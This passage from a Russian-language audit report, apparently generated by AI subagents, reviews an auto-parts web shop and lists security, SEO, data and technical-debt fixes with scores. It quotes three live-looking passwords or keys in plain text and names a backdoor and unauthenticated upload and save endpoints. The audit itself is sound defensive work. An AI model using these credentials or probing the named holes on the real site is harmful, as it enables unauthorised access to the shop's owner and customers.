4. **Двойной поиск** — `product-search.js` (мёртвый) и `search-products.js` (активный)
5. **Дублирование корзины** — `checkout.js` (`cartItems`) vs `catalog.js` (`cart`)
6. **Переопределение `API_BASE_URL`** — `mobile.js` и `settings.js`

### 10.2. Админ-панель

- `desktop.html` содержит **inline-панель управления** (вкладки Каталог, Сайт, Контакты, Соцсети, Данные)
- Плюс отдельная страница `admin-site.html` (9 вкладок, Excel, загрузка фото)
- Inline-панель **не используется** — дублирование функционала
- Скрытие через CSS (`transform: translateX(100%)`) — не security layer

### 10.3. Данные

- `localStorage` vs `sessionStorage` vs JSON-файлы на сервере
- `orders.json` vs `site-data.json` — разрозненные источники
- Дублирование ключей: `cartItems` / `cart`, `registeredUsers` / `users`, `adminOrders` / `orders` / `orderHistory`

---

## 11. ВЫВОДЫ И РЕКОМЕНДАЦИИ

### 11.1. Что сделано хорошо

1. **Функциональность** — богатый набор: CMS, каталог, корзина, чекаут, Excel, загрузка фото, уведомления, настройки, админ-панель
2. **Дизайн** — премиальный визуальный стиль, анимации, glassmorphism, темы
3. **Адаптивность** — отдельная mobile-версия (хотя и с проблемами)
4. **Offline-first** — работа без сервера через `localStorage`
5. **Документация** — подробный `README.md` (65K строк) с архитектурой и roadmap

### 11.2. Что требует немедленного исправления

**Безопасность (сегодня):**
1. Сменить ВСЕ пароли и ключи (`detali.kamaz.99`, `bansheebbyy.46`, `chern2-admin-2026`)
2. Закрыть `save-data.php` и `upload-photo.php` авторизацией
3. Удалить `README.md` и `.md` файлы из web-root (или добавить `deny` в `.htaccess`)
4. Убрать CORS `*` со всех endpoints
5. Добавить CSRF-токены на POST-запросы
6. Заменить `innerHTML` с пользовательскими данными на `textContent` / `escapeHtml`
7. Убрать inline-админ-панель из `desktop.html` или защитить серверно
8. Удалить бэкдор `Ё` из `users.html`
9. Добавить `flock()` в PHP при записи JSON
10. Создать `robots.txt` с запретом на `.git/`, `*.md`, `*.json`

**SEO (эта неделя):**
11. Добавить `meta description`, `title` с ключами, `H1`, `canonical` на все страницы
12. Создать `sitemap.xml`
13. Добавить Open Graph и Schema.org JSON-LD
14. Исправить 302 → 301 в `.htaccess`
15. Решить проблему дубля desktop/mobile

**Данные (эта неделя):**
16. Убрать демо-категории (электроника/игрушки) и заменить на автозапчасти
17. Заменить все placeholder-контакты на реальные
18. Заполнить ИНН/ОГРН в юридических документах
19. Убрать тестовые товары (Samsung, Levi's) из кода

**Технический долг (месяц):**
20. Перейти с JSON-файлов на SQLite/PostgreSQL
21. Реализовать настоящую серверную авторизацию (bcrypt + сессии + JWT)
22. Объединить desktop.js и mobile.js общие функции
23. Удалить мёртвый CSS (~110 KB)
24. Удалить мёртвые JS-модули (`product-search.js`, `firebase-config.js`)
25. Интегрировать платёжный шлюз или убрать фейковые кнопки
26. Добавить email/Telegram-уведомления о заказах
27. Сделать адаптивный дизайн вместо двойного SPA
28. Разбить монолитные JS-файлы на модули
29. Добавить минификацию и `defer`/`async`
30. Убрать `eval()` и анти-отладочный код

### 11.3. Итоговая оценка

| Категория | Балл / 10 |
|-----------|-----------|
| Функциональность | 8/10 |
| Безопасность | **2/10** |
| Архитектура | 4/10 |
| Производительность | 3/10 |
| SEO | **2/10** |
| Кодовая база (чистота) | 3/10 |
| Мобильная версия | 4/10 |
| Документация | 6/10 |
| **ИТОГО** | **32/80** |

**Резюме:** Проект впечатляет масштабом и функциональностью, но содержит критические дыры в безопасности, которые делают его **опасным для использования в продакшене**. При этом архитектурно он построен на здравых идеях (offline-first, дуальный фронт, модульная CMS) и при серьёзном рефакторинге может стать production-ready.

---

*Аудит проведён автоматически с помощью 10 параллельных субагентов. Все цитаты из исходного кода проверены по абсолютным путям файлов.*
